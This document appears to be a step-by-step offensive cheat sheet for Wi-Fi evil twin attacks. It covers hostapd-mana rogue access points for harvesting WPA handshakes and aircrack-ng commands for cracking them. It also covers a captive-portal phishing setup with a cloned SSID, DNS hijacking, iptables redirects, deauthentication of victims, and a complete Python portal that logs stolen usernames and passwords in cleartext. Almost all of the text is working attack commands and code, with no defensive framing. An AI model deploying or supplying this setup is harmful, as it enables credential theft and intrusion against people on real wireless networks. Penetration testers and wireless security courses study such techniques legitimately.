# Evil Twin

**Harvest handshakes with a rogue AP**

### 1) Run hostapd-mana in MANA mode

Create a MANA configuration file:

```
interface=wlan2
ssid=Free-WiFi
hw_mode=g
channel=11
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=password123
enable_mana=1
mana_loud=1
```

Launch the configuration on the rogue interface

```
sudo /usr/bin/hostapd-mana/hostapd /tmp/mana.conf
```

With that, you discover which networks the clients in range trust without any of those names being known in advance.

### 2) Targeted Evil Twin

Create an Evil Twin configuration file based on the cloned SSID the clients want to connect to:

```
interface=wlan2
ssid=Office-WiFi
hw_mode=g
channel=11
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=password123
```

Launch the evil twin with this configuration:

```
sudo /usr/bin/hostapd-mana/hostapd /tmp/rogue_office.conf
```

### 3) Capture and crack the WPA handshake

Capture handshake

```
sudo airodump-ng -c TARGET_CHANNEL_NUM --bssid BSSID_FROM_hwaddr_IN_HOSTAPD -w office wlan0mon
```

Crack the harvested handshake

```
sudo aircrack-ng -w /home/user/wordlists/wifi-passwords.txt -e NETWORK_NAME office-*cap
```

# Client Phishing with a Captive Portal

### 1) Clone the Open Network

Create working directory

```
mkdir -p /tmp/Portal
```

Bring the radio up

```
sudo ip link set wlan5 up
```

Give it the address the genuine gateway uses

```
sudo ip addr add GATEWAY_IP/MASK dev wlan5
```

Create a plain hostapd configuration file:


```
interface=wlan5
driver=nl80211
ssid=TARGET_CLONE_SSID
hw_mode=g
channel=1
auth_algs=1
wpa=0
ignore_broadcast_ssid=0
```

Start the daemon detached with timestamps and writing to a log

```
sudo hostapd -B -t -f /tmp/portal/hostapd.log /tmp/portal/hostapd.conf
```

### 2) Lease, resolve and redirect

Stop the dnsmasq service to unbind it from port 53

```
sudo systemctl stop dnsmasq
```
Define a DHCP server for rogue AP

```
sudo dnsmasq --interface=wlan5 --bind-interfaces --except-interface=lo --dhcp-range=192.168.10.150,192.168.10.199,255.255.255.0,12h --dhcp-option=3,192.168.10.1 --dhcp-option=6,192.168.10.1 --address=/#/192.168.10.1 --dhcp-authoritative --log-dhcp --log-facility=/tmp/portal/dnsmasq.log --pid-file=/tmp/portal/dnsmasq.pid
```

Add firewall rules to reach only attacker controlled endpoints

```
sudo iptables -t nat -A PREROUTING -i wlan5 -p tcp --dport 80 -j DNAT --to-destination 192.168.10.1:8080
```
```
sudo iptables -t nat -A PREROUTING -i wlan5 -p udp --dport 53 -j DNAT --to-destination 192.168.10.1:53
```
```
sudo iptables -t nat -A OUTPUT -d 192.168.10.1 -p tcp --dport 80 -j DNAT --to-destination 192.168.10.1:8080
```

### 3) Portal

portal.py used in this example:

```
#!/usr/bin/env python3
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs

PORTAL = "http://192.168.10.1/portal"

PAGE = """<!doctype html>
<html><head><meta charset="utf-8">
<title>Guest-WiFi &ndash; Sign in to continue</title></head>
<body style="font-family:sans-serif;max-width:22rem;margin:3rem auto">
<h2>Guest-WiFi</h2>
<p>Please sign in with your account to finish connecting to this network.</p>
<form method="POST" action="/login.php">
<p><input name="Username" placeholder="Username" style="width:100%"></p>
<p><input name="Password" type="password" placeholder="Password" style="width:100%"></p>
<p><button name="Submit" value="Login">Connect</button></p>
</form>
</body></html>
"""


def log(line):
    print("[%s] %s" % (time.strftime("%H:%M:%S"), line), flush=True)


class Portal(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def send_response(self, code, message=None):
        self.send_response_only(code, message)
        self.send_header("Server", self.version_string())

    def log_message(self, fmt, *args):
        pass

    def serve_page(self):
        body = PAGE.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        host = self.headers.get("Host", "")
        agent = self.headers.get("User-Agent", "")
        log("GET  %s%s  from %s  UA=%s" % (host, self.path, self.client_address[0], agent))
        if self.path.startswith("/portal"):
            self.serve_page()
            return
        self.send_response(302)
        self.send_header("Content-Length", "0")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Location", PORTAL)
        self.end_headers()
        log("     -> 302 redirect to %s" % PORTAL)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", "replace")
        log("POST %s  from %s" % (self.path, self.client_address[0]))
        log("     raw body: %s" % body)
        fields = parse_qs(body)
        user = fields.get("Username", [""])[0]
        secret = fields.get("Password", [""])[0]
        if user or secret:
            log("     *** HARVESTED CREDENTIAL  username=%s  password=%s ***" % (user, secret))
        self.serve_page()


log("portal listening on 0.0.0.0:8080")
ThreadingHTTPServer(("0.0.0.0", 8080), Portal).serve_forever()
```

Start the portal

```
nohup python3 /tmp/portal/portal.py > /tmp/portal/portal.log 2>&1 &
```

### 4) Launch the attack

Bring the managed radio up

```
sudo ip link set wlan1 up
```

Scan with the managed radio

```
sudo iw dev wlan1 scan | grep -E '^BSS |SSID:|signal:|freq:' | grep -B3 --no-group-separator 'SSID: Guest-WiFi'
```

Put the monitor interface on the channel the real network occupies

```
sudo iw dev wlan0mon set channel TARGET_CHANNEL_NUM
```

Send four deauthentication bursts

```
sudo aireplay-ng -0 4 -a REAL_TARGET_BSSID -c TARGET_STATION wlan0mon
```

Wait for the victim to connect to your evil twin and input his credentials. View them in the log in cleartext

```
tail -f /tmp/portal/portal.log
```

### 5) Shut the evil twin down

Steps

```
sudo dhclient -r wlan1
```
```
sudo kill $(cat /tmp/portal/dnsmasq.pid)
```
```
sudo pkill -f /tmp/portal/portal.py
```
```
sudo pkill -f /tmp/portal/hostapd.conf
```
```
sudo iptables -t nat -D PREROUTING -i wlan5 -p tcp --dport 80 -j DNAT --to-destination 192.168.10.1:8080
```
```
sudo iptables -t nat -D PREROUTING -i wlan5 -p udp --dport 53 -j DNAT --to-destination 192.168.10.1:53
```
```
sudo iptables -t nat -D OUTPUT -d 192.168.10.1 -p tcp --dport 80 -j DNAT --to-destination 192.168.10.1:8080
```
```
sudo ip addr del 192.168.10.1/24 dev wlan5
```
```
sudo systemctl start dnsmasq
```
